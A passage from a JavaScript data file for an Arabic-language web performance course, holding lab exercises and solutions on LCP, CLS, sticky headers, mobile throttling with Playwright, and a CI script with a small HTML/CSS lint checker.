**ملحوظة من التشغيل:** LCP عندنا عدّى من الأول، لأن [[2444]] قريب من حد [[2500]] (الدرس [[2572]] FAIL)، والرقم بيتغيّر حسب حجم الصورة. وتصليح الخط نقله [[2448]] ← [[1768]] من غير ما يغيّر PASS، لأن الصورة كانت مستنية الـ CSS. يعني الفحص PASS مش معناه إن مفيش تحسن. فالأرقام مهمة مش الكلمة بس.

الغلطة: تصلّح الـ modal بـ [[z-index: 99999]] والفحص يفضل FAIL، وتعرف إن السبب الـ stacking context. وخطوة ٨ لو نسيت [[ctrl.abort()]] هتفضل +630.

~~~text الناتج
البداية: 6 FAIL و LCP 2444 PASS على الحافة
التصليح        الفحص اللي اتغيّر                  الرقم
1 CSP          no CSP (2 → 1)                     لسه FAIL
2 mixed        no CSP / mixed content  PASS       0
3 font         LCP فضل PASS                       2448 → 1768
4 hero         CLS <= 0.1  PASS                   0.4651 → 0.0000
5 INP          INP <= 200ms  PASS                 312 → 32
6 z-index      modal above header  PASS           true
7 overflow     no overflow at 360px  PASS         0px
8 leak         no DOM leak  PASS                  +0 nodes
exit 0، و lint: 0 issue(s) in site/wip
~~~` },
            { lvl: 'تطبيق', t: R`**زوّد خطأ للمعمل:** لف صفحة النسخة المكسورة كلها (الـ header والـ main) في [[<div style="overflow: hidden">]]، وزوّد فحص في [[check.mjs]]: بعد [[scrollTo(0, 800)]] الـ header [[top]] بتاعه [[0]].`, done: R`الفحص الجديد FAIL على المكسورة (الـ top سالب قد السكرول: [[-780]] عندنا لأن الصفحة أقصر، و [[-800]] في تمارين درس «Elements»)، و PASS بعد ما شيلت الـ [[overflow]] أو حوّلته [[clip]]. ولو الـ div لافف الـ header بس، [[clip]] مش هيصلّحها: الـ sticky بيلزق جوه أبوه.`, sol: R`~~~html site/broken/index.html: div بيلف الصفحة كلها
<body><div style="overflow: hidden">
<header class="top">...</header>
<main class="wrap">...</main>
</div></body>
~~~
~~~js فحص جديد في check.mjs، قبل الضغطات
await page.evaluate(() => window.scrollTo(0, 800));
await page.waitForTimeout(100);
const headerTop = await page.evaluate(() => Math.round(document.querySelector(".top").getBoundingClientRect().top));
await page.evaluate(() => window.scrollTo(0, 0));
// وزوّد في checks:
["sticky header stays", headerTop === 0, headerTop],
~~~

[[overflow: hidden]] بيعمل scroll container. والـ sticky بيلزق بالنسبة لأقرب scroll container، وده [[div]] اللي مش بيعمل سكرول أصلًا، فالـ header بيطلع مع الصفحة. والأرقام: [[-780]] لأن الصفحة بتسكرول 780 بس، قبل 800.

و [[clip]] بيقص من غير ما يعمل scroll container، فالـ sticky شغال.

**فخ مهم:** لو الـ div لافف الـ header **بس**، [[clip]] مش هيصلّحها. [[sticky]] بيلزق جوه أبوه، وأبوه طوله قد الـ header، فمفيش مكان يتحرك فيه: جرّبناها [[-780]] في الاتنين. عشان كده لازم الـ div يلف الصفحة كلها.

الغلطة: تحط [[overflow-x: hidden]] على layout عشان سكرول جانبي، ومتاخدش بالك إن sticky باظ. اكتب فحص عشان ده بالظبط.

~~~text الناتج (scrollY = 780)
div حوالين الـ header بس:   hidden  -780     clip  -780
div حوالين الصفحة كلها:     hidden  -780     clip  0
من غير overflow:            0
~~~` },
            { lvl: 'تحدي', t: R`**قارن وقيس (موبايل بطيء):** شغّل القياس على عرض ٤١٢ مع latency 150ms و ١٫٦ ميجابت و CPU 4x ([[Network.emulateNetworkConditions]] و [[Emulation.setCPUThrottlingRate]]) للنسختين. عنصر الـ LCP إيه؟ وأكبر ملف فاضل إيه؟`, done: R`عنصر الـ LCP على ٤١٢ صورة الكارت مش الـ hero (زي المعمل)، والـ load حوالي ١٥٫٧ ← ٥٫٥ ثانية (بـ [[hero.png]] ١٫٨ ميجا، وعندنا بـ ٣٫٩ ميجا ٢٧٫٦ ← ٥٫٨)، والملف الأكبر في النسخة المتصلّحة هو الخط، وكاتب الخطوة الجاية (WOFF2 و subset).`, sol: R`~~~js mobile.mjs (الجزء المهم)
const ctx = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 412, height: 915 } });
const page = await ctx.newPage();
const c = await ctx.newCDPSession(page);
await c.send("Network.enable");
await c.send("Network.emulateNetworkConditions", { offline: false, latency: 150, downloadThroughput: 1.6 * 1e6 / 8, uploadThroughput: 750 * 1e3 / 8 });
await c.send("Emulation.setCPUThrottlingRate", { rate: 4 });
const ids = {};
c.on("Network.responseReceived", e => { ids[e.requestId] = { u: e.response.url }; });
c.on("Network.loadingFinished", e => { if (ids[e.requestId]) ids[e.requestId].b = e.encodedDataLength; });
await page.goto("https://shop.test:8443/fixed/", { timeout: 60000 });
~~~

[[downloadThroughput]] بالبايت في الثانية، فـ ١٫٦ ميجابت = 200000. و [[encodedDataLength]] اللي نزل فعلًا، فبترتب وتجيب الأكبر.

**عنصر الـ LCP:** على ٤١٢ صورة **الكارت** مش الـ hero. لأن LCP بيقيس المساحة الظاهرة في الشاشة، والـ hero على الموبايل مساحته صغيرة، والكارت أعرض بالنسبة لها. ده اللي يخليك تقيس على الموبايل، مش تفترض.

**الملف الأكبر بعد التصليح:** الخط، 898 كيلو. الخطوة الجاية: WOFF2 يصغّره لأقل من النص، و subset بالحروف العربية المستخدمة بس (زي [[pyftsubset]]). ولأن [[hero.avif]] 20 كيلو، الخط بقى ٩٦٪ من الصفحة.

الغلطة: تصلّح الـ hero وتقول خلص. بعد كل تصليح، الأكبر بيتغيّر. والرقم 27.6 ثانية هنا أكبر من الدرس (١٥٫٧) لأن PNG المعمل 3.9 ميجا مش 1.8، والنسبة هي المهمة.

~~~text الناتج (412px، 150ms، 1.6 Mbit، CPU 4x)
broken  load 27553 ms   4848 KB   LCP 1896 card.jpg   CLS 0.2018
        hero.png 3936 KB   brand.ttf 898 KB   card.jpg 10 KB
fixed   load 5762 ms    933 KB    LCP 876 card.jpg    CLS 0.0063
        brand.ttf 898 KB   hero.avif 20 KB    card.jpg 10 KB
~~~` },
            { lvl: 'تحدي', t: R`**ابني (CI):** workflow بيشغّل السيرفر في الخلفية، ويستنى يبقى جاهز ([[curl]] في loop بـ timeout)، ويشغّل [[lint.mjs]] و [[check.mjs]] ٣ مرات ويحكم على الوسط في LCP، ويقع لو أي FAIL.`, done: R`على النسخة المتصلّحة الـ job أخضر، ولما رجّعت سطر [[loading="lazy"]] على الـ hero الـ job وقع عند [[lint.mjs]] برسالة [[LCP: first image is lazy]].`, sol: R`~~~yaml .github/workflows/lab.yml
name: lab
on: [push]
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 24
      - run: npm i playwright-core
      - run: npx playwright-core install --with-deps chrome
      - run: bash ci.sh
~~~
~~~bash ci.sh
#!/usr/bin/env bash
set -euo pipefail
node server.mjs > server.log 2>&1 &
SRV=$!
trap 'kill "$SRV" 2>/dev/null' EXIT
timeout 30 bash -c 'until curl -sk -o /dev/null https://127.0.0.1:8443/fixed/; do sleep 1; done'
node lint.mjs site/fixed
: > lcp.txt
for i in 1 2 3; do
  node check.mjs fixed | tee run.txt
  grep -E "^(PASS|FAIL) LCP" run.txt | awk '{print $NF}' >> lcp.txt
done
echo "median LCP: $(sort -n lcp.txt | sed -n 2p) ms"
~~~

- [[node server.mjs &]] مع [[trap]]: السيرفر في الخلفية، ويتقفل مع أي خروج.
- [[until curl -sk]]: ينتظر لحد ما يرد، و [[timeout 30]] بيحدّه. و [[-k]] لأن الشهادة محلية. [[sleep 5]] هش.
- [[lint.mjs]] الأول: سريع ومن غير متصفح، فبيوقع بدري.
- [[set -o pipefail]]: من غيرها [[node check.mjs | tee]] هيرجّع نجاح [[tee]]، والفحص الفاشل مش هيوقف.
- [[sort -n | sed -n 2p]]: وسط ٣ أرقام.

الغلطة: الوسط مش بيحكم هنا، الفحص بيحكم بكل تشغيلة، لأن [[check.mjs]] بيخرج [[1]] على أي FAIL. لو عايز الحكم على الوسط بس، انقل فحص LCP من [[check.mjs]] لسطر مقارنة في [[ci.sh]]. وعلى Ubuntu Chrome لازم يتسطب، ودي شغلة السطر الخامس.

الـ workflow نفسه مااترفعش، لأن المعمل مش repo، فالـ YAML من وثائق GitHub Actions. اللي اتشغّل [[ci.sh]] على الجهاز، و [[trap]] هو نفسه.

~~~text الناتج
النسخة المتصلّحة:
0 issue(s) in site/fixed
median LCP: 1104 ms
exit 0

بعد loading="lazy" على الـ hero:
LCP: first image is lazy
1 issue(s) in site/fixed
exit 1
~~~` },
          ],
          ci: [
            { os: [R`ubuntu`, R`macos`, R`windows`], sh: R`node`, run: R`function lint({ html, css, js }) {
  const issues = [];
  const imgs = [...html.matchAll(/<img\b[^>]*>/g)].map(m => m[0]);
  for (const t of imgs) if (!/\bwidth=/.test(t) || !/\bheight=/.test(t)) issues.push("CLS: img without width/height");
  if (imgs[0] && /loading="lazy"/.test(imgs[0])) issues.push("LCP: first image is lazy");
  if (/<script>\s*\S/.test(html)) issues.push("CSP: inline <script>");
  for (const m of (html + css + js).matchAll(/["'(]http:\/\/[^"')\s]+/g)) issues.push("Mixed content: " + m[0].slice(1));
  if (/<link rel="stylesheet" href="[^"]*font/.test(html)) issues.push("Font: separate render-blocking font CSS");
  for (const m of css.matchAll(/@font-face\s*{[^}]*}/g)) if (!/font-display/.test(m[0])) issues.push("Font: @font-face without font-display");
  for (const m of css.matchAll(/width:\s*1\d\dvw/g)) issues.push("Overflow: " + m[0]);
  const adds = (js.match(/window\.addEventListener\(/g) || []).length;
  const removes = (js.match(/removeEventListener|signal:/g) || []).length;
  if (adds > removes) issues.push("Leak?: window.addEventListener x" + adds);
  return issues;
}
const broken = {
  html: '<link rel="stylesheet" href="/slow/fonts.css"><img class="hero" src="/slow/img/hero.png" loading="lazy" alt=""><img src="/img/card.jpg" alt=""><script>window.analyticsReady = true;</script>',
  css: ".promo { width: 106vw; }",
  js: 'window.addEventListener("resize", () => {}); fetch("http://cdn.test:8080/stock.json");',
};
const fixed = {
  html: '<img class="hero" src="/slow/img/hero.jpg" width="1600" height="900" fetchpriority="high" alt=""><img src="/img/card.jpg" width="400" height="300" loading="lazy" alt=""><script src="/fixed/boot.js"></script>',
  css: '@font-face { font-family: "Brand"; src: url("/slow/fonts/brand.ttf"); font-display: swap; } .promo { padding: 8px; }',
  js: 'window.addEventListener("resize", () => {}, { signal: ctrl.signal }); fetch("/api/stock.json");',
};
for (const [name, site] of [["broken", broken], ["fixed", fixed]]) {
  const issues = lint(site);
  issues.forEach(i => console.log("  " + i));
  console.log(name + ": " + issues.length + " issue(s)");
}`, expect: [R`LCP: first image is lazy`, R`Mixed content: http://cdn.test:8080/stock.json`, R`Overflow: width: 106vw`, R`broken: 8 issue(s)`, R`fixed: 0 issue(s)`] },
          ],
        }
      ]
    }
]);
